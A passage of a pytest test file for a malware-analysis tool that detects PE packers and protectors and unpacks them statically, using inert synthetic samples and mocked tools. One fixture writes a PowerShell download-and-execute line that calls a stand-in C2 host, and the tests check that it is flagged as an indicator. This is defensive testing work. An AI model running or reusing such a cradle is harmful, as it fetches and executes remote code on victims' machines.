"""PE packer detection + static unpacking (tools mocked; nothing is executed)."""

from __future__ import annotations

import subprocess
import sys
from pathlib import Path

import pytest

pytest.importorskip("pefile")

import pefile  # noqa: E402

from docutracex.parsers import pe, unpack  # noqa: E402

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "scripts"))
import make_samples as ms  # noqa: E402

_UPX_PE = ms.packed_pe_exe()   # inert PE with UPX0/UPX1 sections, no code


def _pe(blob: bytes):
    return pefile.PE(data=blob, fast_load=True)


def test_heuristics_upx_by_sections() -> None:
    hits = unpack.heuristics(_UPX_PE, _pe(_UPX_PE))
    assert [h["family"] for h in hits] == ["upx"]


def test_heuristics_markers() -> None:
    base = _UPX_PE.replace(b"UPX0", b"AAAA").replace(b"UPX1", b"BBBB")
    assert unpack.heuristics(base, _pe(base)) == []
    au3 = base + b"\0" * 64 + b"AU3!EA06" + b"\0" * 64
    assert [h["family"] for h in unpack.heuristics(au3, _pe(au3))] == ["autoit"]
    inno = base + b"Inno Setup Setup Data (6.2.0)"
    assert "inno" in [h["family"] for h in unpack.heuristics(inno, _pe(inno))]
    nsis = base + b"\xef\xbe\xad\xdeNullsoftInst"
    assert "nsis" in [h["family"] for h in unpack.heuristics(nsis, _pe(nsis))]
    zsfx = base + b"PK\x03\x04" + b"\0" * 100
    assert "sfxzip" in [h["family"] for h in unpack.heuristics(zsfx, _pe(zsfx))]


def test_no_static_protector() -> None:
    blob = _UPX_PE.replace(b"UPX0", b".vmp0").replace(b"UPX1", b".vmp1")
    pe_ = _pe(blob)
    assert unpack.no_static_hits(pe_) == ["VMProtect"]
    rec = unpack.process(Path("x.exe"), blob, pe_, None, use_die=False)
    assert rec["status"] == "no_static"
    assert rec["findings"][0]["rule"] == "pe_protector"


def test_die_families_mapping() -> None:
    die = {"status": "ok", "detects": [
        {"type": "Packer", "name": "UPX", "version": "4.02", "info": "", "string": "Packer: UPX(4.02)"},
        {"type": "Protector", "name": "Themida/Winlicense", "version": "3.x", "info": "", "string": ""},
        {"type": "Compiler", "name": "Microsoft Visual C/C++", "version": "", "info": "", "string": ""},
        {"type": "Archive", "name": "ZIP", "version": "", "info": "", "string": ""},
    ]}
    fams, other = unpack.die_families(die)
    assert [f["family"] for f in fams] == ["upx", "sfxzip"]
    assert fams[0]["label"] == "UPX 4.02"
    assert other == ["Themida/Winlicense 3.x"]


def test_detect_only_without_out_dir() -> None:
    rec = unpack.process(Path("x.exe"), _UPX_PE, _pe(_UPX_PE), None, use_die=False)
    assert rec["status"] == "detected" and "UPX" in rec["detail"]


def test_upx_not_provisioned(tmp_path, monkeypatch) -> None:
    monkeypatch.setattr(unpack, "upx_exe", lambda: None)
    p = tmp_path / "s.exe"
    p.write_bytes(_UPX_PE)
    rec = unpack.process(p, _UPX_PE, _pe(_UPX_PE), tmp_path / "out", use_die=False)
    assert rec["status"] == "not_provisioned"
    assert any(f["rule"] == "pe_unpack_failed" for f in rec["findings"])


def test_upx_unpacked_and_repair_retry(tmp_path, monkeypatch) -> None:
    exe = tmp_path / "upx.exe"
    exe.write_bytes(b"MZ")
    monkeypatch.setattr(unpack, "upx_exe", lambda: exe)
    calls: list[list[str]] = []

    def fake_run(cmd, timeout, cwd=None, env=None):
        calls.append(cmd)
        if len(calls) == 1:        # first try fails (hacked header)
            return {"rc": 1, "out": "", "err": "NotPackedException", "timed_out": False,
                    "duration_s": 0.1}
        Path(cmd[cmd.index("-o") + 1]).write_bytes(b"MZunpacked")
        return {"rc": 0, "out": "", "err": "", "timed_out": False, "duration_s": 0.1}

    from docutracex import proctools
    monkeypatch.setattr(proctools, "run_bounded", fake_run)
    blob = _UPX_PE.replace(b"UPX0", b"XYZ0").replace(b"UPX1", b"XYZ1")
    blob = blob[:0x300] + b"UPX!" + blob[0x304:]   # marker only -> detected by "UPX!"
    p = tmp_path / "s.exe"
    p.write_bytes(blob)
    rec = unpack.process(p, blob, _pe(blob), tmp_path / "out", use_die=False)
    assert rec["status"] == "unpacked", rec
    assert "repaired" in rec["tool"]
    assert rec["files"][0]["name"].endswith(".unpacked.exe")
    assert rec["_files"] and Path(rec["_files"][0][0]).read_bytes() == b"MZunpacked"
    assert any(f["rule"] == "pe_unpacked" and f["severity"] == "medium" for f in rec["findings"])


def test_pe_analyze_skips_floss_capa_when_unpacked(tmp_path, monkeypatch) -> None:
    called = []
    monkeypatch.setattr(pe, "_run_floss", lambda p, *_: called.append("floss") or {})
    monkeypatch.setattr(pe, "_run_capa", lambda p: called.append("capa") or {})

    def fake_process(path, blob, pe_, out_dir, use_die=True):
        return {"status": "unpacked", "detail": "UPX: ok", "tool": "upx -d", "detected": [],
                "files": [{"name": "a.exe", "size": 2}], "scripts": [],
                "_files": [(str(tmp_path / "a.exe"), "a.exe")], "findings": []}

    monkeypatch.setattr(unpack, "process", fake_process)
    p = tmp_path / "s.exe"
    p.write_bytes(_UPX_PE)
    r = pe.analyze(p, "s.exe", run_tools=True, unpack_dir=tmp_path / "u")
    assert called == []
    assert r["floss"]["status"] == "skipped" and "unpacked" in r["floss"]["detail"]
    assert [(c["path"], c["filename"], c["recipe"][0]) for c in r["_children"]] == [
        (str(tmp_path / "a.exe"), "a.exe", "unpack")]
    assert r["unpack"]["status"] == "unpacked" and "_files" not in r["unpack"]


def _fake_upx(path, out):
    """Stand-in for upx -d: 'unpacks' a script and a PE into the output dir."""
    out.mkdir(parents=True, exist_ok=True)
    (out / "payload.ps1").write_text(
        "IEX (New-Object Net.WebClient).DownloadString('http://unpacked-c2.example/inv.ps1')\n")
    (out / "inner.exe").write_bytes(ms.packed_pe_exe().replace(b"UPX0", b".text").replace(b"UPX1", b".data"))
    return {"status": "ok", "tool": "upx -d (mock)", "detail": "unpacked", "duration_s": 0.1}


@pytest.fixture()
def _client(tmp_path, monkeypatch):
    from fastapi.testclient import TestClient

    from docutracex.app import create_app
    from docutracex.config import settings
    monkeypatch.setattr(settings, "cases_dir", tmp_path / "cases")
    (tmp_path / "cases").mkdir()
    monkeypatch.setitem(unpack._UNPACKERS, "upx", _fake_upx)
    monkeypatch.setattr(unpack, "run_die", lambda p: {"status": "not_provisioned"})
    return TestClient(create_app())


def _run(client, name, data):
    import time

    from docutracex.config import settings
    r = client.post("/api/cases", files={"file": (name, data)}).json()
    for _ in range(1200):
        t = next((x for x in client.get("/api/tasks").json()["tasks"] if x["id"] == r["task"]["id"]), {})
        if t.get("state") in ("completed", "failed"):
            break
        time.sleep(0.05)
    return settings.cases_dir / r["analysis_id"] / "results"


def _flat(nodes):
    for n in nodes:
        yield n
        yield from _flat(n.get("children") or [])


def test_unpacked_files_become_nested_children(_client) -> None:
    import json
    res = _run(_client, "sample_packed.exe", _UPX_PE)
    item = json.loads((res / "msi.json").read_text())["items"][0]
    assert item["unpack"]["status"] == "unpacked" and "_children" not in item
    tree = json.loads((res / "nested.json").read_text())["tree"]
    kids = {n["filename"]: n for n in tree if n.get("source") == "unpack"}
    assert set(kids) == {"payload.ps1", "inner.exe"}
    assert kids["payload.ps1"]["recipe"] == ["unpack", "upx"]
    assert "ps_download" in {f["rule"] for f in kids["payload.ps1"].get("findings") or []}
    iocs = {i["value"] for i in json.loads((res / "iocs.json").read_text())["iocs"]}
    assert "http://unpacked-c2.example/inv.ps1" in iocs
    # the unpacked script is not collected again as a top-level script
    ps = json.loads((res / "powershell.json").read_text()) if (res / "powershell.json").exists() else {"scripts": []}
    assert not [s for s in ps["scripts"] if not s.get("from_nested")]


def test_packed_pe_inside_an_archive_is_unpacked_too(_client) -> None:
    import io
    import json
    import zipfile
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("factura_visor.exe", _UPX_PE)
    res = _run(_client, "factura.zip", buf.getvalue())
    nodes = list(_flat(json.loads((res / "nested.json").read_text())["tree"]))
    exe = next(n for n in nodes if n["filename"] == "factura_visor.exe")
    assert {"payload.ps1", "inner.exe"} <= {c["filename"] for c in exe.get("children") or []}
    assert next(c for c in exe["children"] if c["filename"] == "payload.ps1")["recipe"] == ["unpack", "upx"]


@pytest.mark.skipif(__import__("importlib").util.find_spec("debloat") is None, reason="debloat not installed")
def test_debloat_padded_pe(tmp_path) -> None:
    from docutracex.parsers import debloat_pe
    src = tmp_path / "big.exe"
    src.write_bytes(ms.bloated_exe())
    rec = debloat_pe.run(src, tmp_path / "out" / "big.exe")
    assert rec["status"] == "debloated" and rec["removed"] > 20 * 1024 * 1024
    assert (tmp_path / "out" / "big.exe").read_bytes()[:2] == b"MZ"
    small = tmp_path / "small.exe"
    small.write_bytes(ms.lief_helper_dll())
    assert debloat_pe.run(small, tmp_path / "o2" / "s.exe")["status"] == "skipped"


@pytest.mark.skipif(__import__("importlib").util.find_spec("debloat") is None, reason="debloat not installed")
def test_bloated_case_real_binary_is_nested(_client) -> None:
    import json
    res = _run(_client, "sample_bloated_invoice.exe", ms.bloated_exe())
    item = json.loads((res / "msi.json").read_text())["items"][0]
    assert item["debloat"]["status"] == "debloated"
    assert "pe_bloated" in {f["rule"] for f in item["findings"]}
    assert item["unpack"]["status"] == "skipped"
    tree = json.loads((res / "nested.json").read_text())["tree"]
    child = next(n for n in tree if n.get("source") == "debloat")
    assert child["recipe"][0] == "debloat" and child["kind"] == "binary"
    # the real binary's own analysis (LIEF etc.) ran on the child
    assert "lief_forwarded_exports" in {f["rule"] for f in child.get("findings") or []} or not \
        __import__("importlib").util.find_spec("lief")


def test_debloat_log_callback_takes_print_keywords() -> None:
    from docutracex.parsers import debloat_pe
    debloat_pe._quiet("Section: .text", end="\t", flush=True)       # debloat >= 1.7 logs like print()


@pytest.mark.skipif(__import__("importlib").util.find_spec("debloat") is None, reason="debloat not installed")
def test_debloat_bloated_section_without_overlay(tmp_path) -> None:
    """No overlay → debloat checks each section's compression (the path that logs with end=/flush=)."""
    from docutracex.parsers import debloat_pe
    src = tmp_path / "bloated.exe"
    src.write_bytes(ms.bloated_section_exe())
    rec = debloat_pe.run(src, tmp_path / "out" / "bloated.exe")
    assert rec["status"] != "error", rec


def test_dotnet_obfuscator_is_not_a_stub(monkeypatch) -> None:
    """DIE calls ConfuserEx a 'protector': on a .NET assembly that is obfuscation, not a
    stub hiding the code — FLOSS / capa still run and no 'unpacking not possible' finding."""
    import pefile

    from docutracex.parsers import unpack
    monkeypatch.setattr(unpack, "run_die", lambda p: {"status": "ok"})
    monkeypatch.setattr(unpack, "die_families", lambda d: ([], ["Confuser 1.X"]))
    import tempfile
    from pathlib import Path
    with tempfile.TemporaryDirectory() as t:
        p = Path(t) / "a.exe"
        p.write_bytes(ms.dotnet_loader_exe())
        rec = unpack.process(p, p.read_bytes(), pefile.PE(str(p)), None)
        assert rec["status"] == "obfuscated" and "Confuser 1.X" in rec["detail"] and not rec["findings"]
        n = Path(t) / "n.exe"
        n.write_bytes(ms.code_loader_exe())                       # the same label on a native PE: still a protector
        rec2 = unpack.process(n, n.read_bytes(), pefile.PE(str(n)), None)
        assert rec2["status"] == "no_static" and rec2["findings"][0]["rule"] == "pe_protector"


_INNO_NEW = ms.inno_new_exe()        # inert Inno Setup 6.4+ stand-in (loader revision 2)
_TOO_NEW = ("Warning: Unexpected setup loader revision: 2 Warning: Setup loader checksum mismatch! "
            "Could not determine setup data version!")


def test_inno_without_payload_fails_cleanly(tmp_path, monkeypatch) -> None:  # noqa: ANN001
    from docutracex import proctools
    ie = tmp_path / "innoextract.exe"
    ie.write_bytes(b"MZ")
    monkeypatch.setattr(proctools, "run_bounded", lambda *a, **k: {
        "rc": 1, "out": "", "err": _TOO_NEW, "timed_out": False, "duration_s": 0.1})
    monkeypatch.setattr(unpack, "innoextract_exe", lambda: ie)
    p = tmp_path / "setup.exe"
    p.write_bytes(_INNO_NEW)
    rec = unpack.process(p, _INNO_NEW, _pe(_INNO_NEW), tmp_path / "out", use_die=False)
    f = next(x for x in rec["findings"] if x["rule"] == "pe_unpack_failed")
    assert rec["status"] == "failed" and f["severity"] == "low" and "newer than innoextract 1.9 reads" in f["detail"]
    assert "checksum mismatch" not in f["detail"]                     # the raw noise stays out of the finding
    monkeypatch.setattr(unpack, "innoextract_exe", lambda: None)
    rec = unpack.process(p, _INNO_NEW, _pe(_INNO_NEW), tmp_path / "out2", use_die=False)
    assert rec["status"] == "not_provisioned" and "Retry innoextract" in rec["detail"]


def test_code_protectors_are_named_from_their_layout() -> None:
    """VMProtect 3.x (random section name, not paged), CodeVirtualizer, Alcatraz, Perses and es3n1n are named
    as code protection (FLOSS / capa still run: nothing is packed); Enigma Protector as a protector with no
    static unpacker."""
    import sys as _s
    from pathlib import Path as _P

    import pefile
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    want = {"sample_vmprotect3_layout.exe": ("VMProtect 3.x", "virtualiser"),
            "sample_codevirtualizer_layout.exe": ("Oreans CodeVirtualizer (TIGER VM)", "virtualiser"),
            "sample_alcatraz_layout.exe": ("Alcatraz", "obfuscator"),
            "sample_perses_layout.exe": ("Perses", "obfuscator"),
            "sample_es3n1n_layout.exe": ("es3n1n/obfuscator", "obfuscator")}
    for name, data in ms.protector_layout_exes().items():
        pe = pefile.PE(data=data, fast_load=True)
        rec = unpack.process(_P(name), data, pe, None, use_die=False)
        if name in want:
            label, kind = want[name]
            (hit,) = rec["code_protection"]
            assert hit["label"].startswith(label) and hit["kind"] == kind, (name, hit)
            assert rec["status"] == "none" and not rec["no_static"], name       # not packed: FLOSS / capa run
            if name == "sample_vmprotect3_layout.exe":
                # three functions start with mutated code that enters the VM section; the VM's handler code is the
                # 3.12 generation's; three imports are redirected into the VM section
                assert hit["functions"] == 3 and hit["entries"] == [0x1000, 0x1010, 0x1020], hit
                assert hit["version"] == "3.12" and hit["imports"] == {"slots": 3, "dlls": ["kernel32.dll"]}, hit
                assert any("at least 3 function(s) inside it, VM code of the 3.12.x generation, 3 import(s) redirected"
                           in f["detail"] for f in rec["findings"]), rec["findings"]
            if name == "sample_codevirtualizer_layout.exe":
                # the program's functions that start with a jump into .rtcod are the virtualised ones: 4 of the 6
                # (0x1050 is a leaf function: no .pdata entry, found by the call to it)
                assert hit["functions"] == 4 and hit["entries"] == [0x1000, 0x1010, 0x1020, 0x1050], hit
                assert any("4 function(s) inside it (at 0x1000, 0x1010, 0x1020, 0x1050)" in f["detail"] for f in rec["findings"])
            rule = "pe_code_virtualised" if kind == "virtualiser" else "pe_code_obfuscated"
            assert any(f["rule"] == rule and label in f["detail"] for f in rec["findings"]), rec["findings"]
        else:
            assert rec["no_static"] == ["Enigma Protector"] and rec["status"] == "no_static"
            assert "code_protection" not in rec
    plain = ms.protector_layout_exes()["sample_alcatraz_layout.exe"]
    pe = pefile.PE(data=plain, fast_load=True)
    pe.sections[-1].Name = b".text2\0\0"                     # a second code section of any other name: nothing
    assert unpack.code_protection(pefile.PE(data=pe.write(), fast_load=True)) == []


def test_ent8_by_name_signature_and_layout() -> None:
    """ent8 is named from its sections, from its signature in the DOS stub when they are renamed, and from its
    layout when both are gone; one trait missing in the layout and it is nobody's."""
    import sys as _s
    from pathlib import Path as _P

    import pefile
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms

    def look(data: bytes) -> dict:
        return unpack.process(_P("x.exe"), data, pefile.PE(data=data, fast_load=True), None, use_die=False)

    def changed(data: bytes, edit) -> bytes:  # noqa: ANN001
        pe = pefile.PE(data=data, fast_load=True)
        edit(pe)
        return bytes(pe.write())

    def rename(pe) -> None:  # noqa: ANN001
        for i, s in enumerate(pe.sections[-3:]):
            s.Name = f".s{i}".encode().ljust(8, b"\0")

    for bits in (64, 32):
        full, bare = ms.ent8_layout_exe(bits=bits), ms.ent8_layout_exe(named=False, bits=bits)
        for data, by, label in ((full, "name", "ent8"), (changed(full, rename), "signature", "ent8"),
                                (bare, "layout", "ent8 (by its layout)")):
            hit = unpack.ent8(pefile.PE(data=data, fast_load=True))
            assert hit and hit["by"] == by and hit["label"] == label, (bits, by, hit)
            rec = look(data)
            assert rec["status"] == "no_static" and rec["no_static"] == [label], rec
            (f,) = [x for x in rec["findings"] if x["rule"] == "pe_protector"]
            assert f["severity"] == "high" and "virtual machine" in f["detail"] and f["evidence"] == hit["evidence"]

        table = 3 if bits == 64 else 5
        edits = {
            "entry point in .text": lambda pe: setattr(pe.OPTIONAL_HEADER, "AddressOfEntryPoint", 0x1000),
            "table where the linker puts it": lambda pe: setattr(pe.OPTIONAL_HEADER.DATA_DIRECTORY[table], "VirtualAddress", 0x5000),
            "keys not writable": lambda pe: setattr(pe.sections[-3], "Characteristics", 0x40000040),
            "loader writable": lambda pe: setattr(pe.sections[-2], "Characteristics", 0xE0000020),
            ".text in clear": lambda pe: pe.set_bytes_at_offset(0x1000, b"\x90" * 0x3000),
            "packed code empty": lambda pe: pe.set_bytes_at_offset(0xE000, bytes(0x6000)),
            "not written as in memory": lambda pe: setattr(pe.sections[1], "PointerToRawData", 0x3E00),
        }
        for why, edit in edits.items():
            assert unpack.ent8(pefile.PE(data=changed(bare, edit), fast_load=True)) is None, (bits, why)
    # a section that only starts like its own, and the other protectors, are not it
    other = changed(bare, lambda pe: (setattr(pe.sections[-1], "Name", b".ent8abc"),
                                      setattr(pe.OPTIONAL_HEADER, "AddressOfEntryPoint", 0x1000)))
    assert unpack.ent8(pefile.PE(data=other, fast_load=True)) is None and unpack.ent8(None) is None
    for name, data in ms.protector_layout_exes().items():
        assert unpack.ent8(pefile.PE(data=data, fast_load=True)) is None, name


def test_fsg2_is_unpacked_without_running_it(tmp_path) -> None:  # noqa: ANN001
    import random
    import sys as _s
    from pathlib import Path as _P

    import pefile

    from docutracex.parsers import fsg
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    good = ms.fsg2_exe()
    src = tmp_path / "factura.exe"
    src.write_bytes(good)
    rec = unpack.process(src, good, pefile.PE(data=good, fast_load=True), tmp_path / "o", use_die=False)
    assert (rec["status"], rec["family"], rec["no_static"]) == ("unpacked", "fsg", []), rec
    assert [f["rule"] for f in rec["findings"]] == ["pe_unpacked"]
    ((path, name),) = rec["_files"]
    assert name == "factura.unpacked.exe"
    new = _P(path).read_bytes()
    pe = pefile.PE(data=new)
    assert [(e.dll, [i.name or i.ordinal for i in e.imports]) for e in pe.DIRECTORY_ENTRY_IMPORT] == [
        (b"kernel32.dll", [b"CreateFileA", b"WriteFile", b"WinExec"]), (b"wininet.dll", [b"InternetOpenA", b"InternetReadFile", 17])]
    assert pe.OPTIONAL_HEADER.AddressOfEntryPoint == 0x1230 and pe.get_data(0x1230, 3) == b"\x55\x8b\xec"
    assert b"http://cdn-update.example.net/factura-2026-0187.bin" in new and not fsg.detect(pe)
    assert not unpack.heuristics(new, pe) and not unpack.no_static_hits(pe, new)

    rnd = random.Random(5)
    for i in range(150):                                   # damaged: a reason, never another exception
        bad = bytearray(good)
        for _ in range(1 + i % 4):
            bad[rnd.choice((rnd.randrange(0x18A, 0x290), rnd.randrange(0x400, len(bad))))] ^= 1 << rnd.randrange(8)
        if i % 10 == 0:
            del bad[rnd.randrange(0x400, len(bad)):]
        try:
            fsg.unpack(bytes(bad), pefile.PE(data=bytes(bad), fast_load=True))
        except (fsg.Unreadable, pefile.PEFormatError):
            pass


def test_fsg1_is_unpacked_without_running_it(tmp_path) -> None:  # noqa: ANN001
    import random
    import sys as _s
    from pathlib import Path as _P

    import pefile

    from docutracex.parsers import fsg
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    good = ms.fsg1_exe()
    src = tmp_path / "factura.exe"
    src.write_bytes(good)
    rec = unpack.process(src, good, pefile.PE(data=good, fast_load=True), tmp_path / "o", use_die=False)
    assert (rec["status"], rec["family"], rec["no_static"]) == ("unpacked", "fsg", []), rec
    ((path, _name),) = rec["_files"]
    new = _P(path).read_bytes()
    pe = pefile.PE(data=new)
    assert [(e.dll, [i.name or i.ordinal for i in e.imports]) for e in pe.DIRECTORY_ENTRY_IMPORT] == [
        (b"kernel32.dll", [b"CreateFileA", b"WriteFile", b"WinExec"]), (b"wininet.dll", [b"InternetOpenA", b"InternetReadFile", 17])]
    assert pe.OPTIONAL_HEADER.AddressOfEntryPoint == 0x1230 and pe.get_data(0x1230, 3) == b"\x55\x8b\xec"
    assert b"http://cdn-update.example.net/factura-2026-0188.bin" in new and not fsg.detect(pe)
    assert not unpack.heuristics(new, pe) and not unpack.no_static_hits(pe, new)

    rnd = random.Random(7)
    for i in range(200):                                   # damaged: a reason, never another exception
        bad = bytearray(good)
        for _ in range(1 + i % 4):
            bad[rnd.choice((rnd.randrange(0x1D0, 0x1DA), rnd.randrange(0x400, len(bad))))] ^= 1 << rnd.randrange(8)
        if i % 10 == 0:
            del bad[rnd.randrange(0x400, len(bad)):]
        try:
            fsg.unpack(bytes(bad), pefile.PE(data=bytes(bad), fast_load=True))
        except (fsg.Unreadable, pefile.PEFormatError):
            pass


def test_mpress_is_unpacked_without_running_it(tmp_path) -> None:  # noqa: ANN001
    import lzma
    import random
    import sys as _s
    from pathlib import Path as _P

    import pefile

    from docutracex.parsers import mpress
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    rnd = random.Random(9)
    for lzmat in (False, True):
        good = ms.mpress_exe(lzmat=lzmat)
        src = tmp_path / f"factura{lzmat}.exe"
        src.write_bytes(good)
        rec = unpack.process(src, good, pefile.PE(data=good, fast_load=True), tmp_path / f"o{lzmat}", use_die=False)
        assert (rec["status"], rec["family"], rec["no_static"]) == ("unpacked", "mpress", []), rec
        ((path, _name),) = rec["_files"]
        new = _P(path).read_bytes()
        pe = pefile.PE(data=new)
        assert [(e.dll, [i.name or i.ordinal for i in e.imports]) for e in pe.DIRECTORY_ENTRY_IMPORT] == [
            (b"kernel32.dll", [b"CreateFileA", b"WriteFile", b"WinExec"]), (b"wininet.dll", [b"InternetOpenA", b"InternetReadFile", 17])]
        assert pe.OPTIONAL_HEADER.AddressOfEntryPoint == 0x1230 and pe.get_data(0x1230, 3) == b"\x55\x8b\xec"
        assert pe.get_data(0x1300, 5) == b"\xe8" + (0x1230 - 0x1305).to_bytes(4, "little", signed=True)
        assert b"http://cdn-update.example.net/factura-2026-0189.bin" in new and not mpress.detect(pe)
        assert not unpack.heuristics(new, pe) and not unpack.no_static_hits(pe, new)
        for i in range(150):                               # damaged: a reason, never another exception
            bad = bytearray(good)
            for _ in range(1 + i % 4):
                bad[rnd.randrange(0x200, len(bad))] ^= 1 << rnd.randrange(8)
            if i % 10 == 0:
                del bad[rnd.randrange(0x400, len(bad)):]
            try:
                mpress.unpack(bytes(bad), pefile.PE(data=bytes(bad), fast_load=True))
            except (mpress.Unreadable, pefile.PEFormatError):
                pass
    # a match in LZMAT, and LZMA with the settings the standard library refuses
    assert mpress._lzmat(b"A\x80\x00\x02", 100) == b"AAAAAA"
    data = good[:4000] * 2
    raw = lzma.compress(data, format=lzma.FORMAT_RAW, filters=[{"id": lzma.FILTER_LZMA1, "lc": 1, "lp": 2, "pb": 3}])
    assert mpress._lzma1(raw, len(data), 1, 2, 3) == data
    for _ in range(150):
        bad = bytearray(raw)
        bad[rnd.randrange(len(bad))] ^= 1 << rnd.randrange(8)
        try:
            mpress._lzma1(bytes(bad), len(data), 5, 0, 2)
        except mpress.Unreadable:
            pass


def test_aspack_is_unpacked_without_running_it(tmp_path) -> None:  # noqa: ANN001
    import random
    import sys as _s
    from pathlib import Path as _P

    import pefile

    from docutracex.parsers import aspack
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    rnd = random.Random(11)
    for key in (5, None):                                  # calls marked with a byte, or every one
        good = ms.aspack_exe(key=key)
        src = tmp_path / f"factura{key}.exe"
        src.write_bytes(good)
        rec = unpack.process(src, good, pefile.PE(data=good, fast_load=True), tmp_path / f"o{key}", use_die=False)
        assert (rec["status"], rec["family"], rec["no_static"]) == ("unpacked", "aspack", []), rec
        ((path, _name),) = rec["_files"]
        new = _P(path).read_bytes()
        pe = pefile.PE(data=new)
        assert [(e.dll, [i.name or i.ordinal for i in e.imports]) for e in pe.DIRECTORY_ENTRY_IMPORT] == [
            (b"kernel32.dll", [b"CreateFileA", b"WriteFile", b"WinExec"]), (b"wininet.dll", [b"InternetOpenA", b"InternetReadFile", 17])]
        assert pe.OPTIONAL_HEADER.AddressOfEntryPoint == 0x1230 and pe.get_data(0x1230, 3) == b"\x55\x8b\xec"
        assert pe.get_data(0x1300, 5) == b"\xe8" + (0x2B if key else 0x230 - 0x305).to_bytes(4, "little", signed=True)
        assert b"http://cdn-update.example.net/factura-2026-0190.bin" in new and not aspack.detect(pe)
        assert not unpack.heuristics(new, pe) and not unpack.no_static_hits(pe, new)
        for i in range(150):                               # damaged: a reason, never another exception
            bad = bytearray(good)
            for _ in range(1 + i % 4):
                bad[rnd.randrange(0x400, len(bad))] ^= 1 << rnd.randrange(8)
            if i % 10 == 0:
                del bad[rnd.randrange(0x400, len(bad)):]
            try:
                aspack.unpack(bytes(bad), pefile.PE(data=bytes(bad), fast_load=True))
            except (aspack.Unreadable, pefile.PEFormatError):
                pass
    for n in (1, 2, 40, 3000):                             # short and long matches, near and far
        data = bytes(rnd.randrange(4) for _ in range(n)) + bytes(n) + rnd.randbytes(n) * 3
        assert aspack._decompress(ms._aspack_pack(data), len(data))[:len(data)] == data


def test_mew_is_unpacked_without_running_it(tmp_path) -> None:  # noqa: ANN001
    import random
    import sys as _s
    from pathlib import Path as _P

    import pefile

    from docutracex.parsers import mew
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    rnd = random.Random(13)
    for plain in (False, True):                            # with LZMA, and only with aPLib
        good = ms.mew_exe(plain=plain)
        src = tmp_path / f"factura{plain}.exe"
        src.write_bytes(good)
        rec = unpack.process(src, good, pefile.PE(data=good, fast_load=True), tmp_path / f"o{plain}", use_die=False)
        assert (rec["status"], rec["family"], rec["no_static"]) == ("unpacked", "mew", []), rec
        ((path, _name),) = rec["_files"]
        new = _P(path).read_bytes()
        pe = pefile.PE(data=new)
        assert [(e.dll, [i.name or i.ordinal for i in e.imports]) for e in pe.DIRECTORY_ENTRY_IMPORT] == [
            (b"kernel32.dll", [b"CreateFileA", b"WriteFile", b"WinExec"]), (b"wininet.dll", [b"InternetOpenA", b"InternetReadFile", 17])]
        assert pe.OPTIONAL_HEADER.AddressOfEntryPoint == 0x1230 and pe.get_data(0x1230, 3) == b"\x55\x8b\xec"
        assert b"http://cdn-update.example.net/factura-2026-0191.bin" in new and not mew.detect(pe)
        assert not unpack.heuristics(new, pe) and not unpack.no_static_hits(pe, new)
        for i in range(150):                               # damaged: a reason, never another exception
            bad = bytearray(good)
            for _ in range(1 + i % 4):
                bad[rnd.randrange(0x200, len(bad))] ^= 1 << rnd.randrange(8)
            if i % 10 == 0:
                del bad[rnd.randrange(0x200, len(bad)):]
            try:
                mew.unpack(bytes(bad), pefile.PE(data=bytes(bad), fast_load=True))
            except (mew.Unreadable, pefile.PEFormatError):
                pass


def test_pecompact_is_unpacked_without_running_it(tmp_path) -> None:  # noqa: ANN001
    import random
    import sys as _s
    from pathlib import Path as _P

    import pefile

    from docutracex.parsers import pecompact
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    rnd = random.Random(17)
    for small in (False, True):                            # with LZMA, and with its small codec
        good = ms.pecompact_exe(small=small)
        src = tmp_path / f"factura{small}.exe"
        src.write_bytes(good)
        rec = unpack.process(src, good, pefile.PE(data=good, fast_load=True), tmp_path / f"o{small}", use_die=False)
        assert (rec["status"], rec["family"], rec["no_static"]) == ("unpacked", "pecompact", []), rec
        ((path, _name),) = rec["_files"]
        new = _P(path).read_bytes()
        pe = pefile.PE(data=new)
        assert [(e.dll, [i.name or i.ordinal for i in e.imports]) for e in pe.DIRECTORY_ENTRY_IMPORT] == [
            (b"kernel32.dll", [b"CreateFileA", b"WriteFile", b"WinExec"]), (b"wininet.dll", [b"InternetOpenA", b"InternetReadFile", 17])]
        assert pe.OPTIONAL_HEADER.AddressOfEntryPoint == 0x1230 and pe.get_data(0x1230, 3) == b"\x55\x8b\xec"
        assert pe.get_data(0x1300, 5) == b"\xe8" + (0x2B).to_bytes(4, "little")
        assert b"http://cdn-update.example.net/factura-2026-0192.bin" in new and not pecompact.detect(pe)
        assert not unpack.heuristics(new, pe) and not unpack.no_static_hits(pe, new)
        for i in range(150):                               # damaged: a reason, never another exception
            bad = bytearray(good)
            for _ in range(1 + i % 4):
                bad[rnd.randrange(0x400, len(bad))] ^= 1 << rnd.randrange(8)
            if i % 10 == 0:
                del bad[rnd.randrange(0x400, len(bad)):]
            try:
                pecompact.unpack(bytes(bad), pefile.PE(data=bytes(bad), fast_load=True))
            except (pecompact.Unreadable, pefile.PEFormatError):
                pass
    for n in (1, 2, 40, 3000, 30000):                      # matches near and far, new and repeated
        data = bytes(rnd.randrange(4) for _ in range(n)) + bytes(n) + rnd.randbytes(n) * 3
        assert pecompact._fibonacci(ms._fibonacci_pack(data), len(data)) == data


def test_rlpack_is_unpacked_without_running_it(tmp_path) -> None:  # noqa: ANN001
    import random
    import sys as _s
    from pathlib import Path as _P

    import pefile

    from docutracex.parsers import rlpack
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    good = ms.rlpack_exe()
    src = tmp_path / "factura.exe"
    src.write_bytes(good)
    rec = unpack.process(src, good, pefile.PE(data=good, fast_load=True), tmp_path / "o", use_die=False)
    assert (rec["status"], rec["family"], rec["no_static"]) == ("unpacked", "rlpack", []), rec
    ((path, _name),) = rec["_files"]
    new = _P(path).read_bytes()
    pe = pefile.PE(data=new)
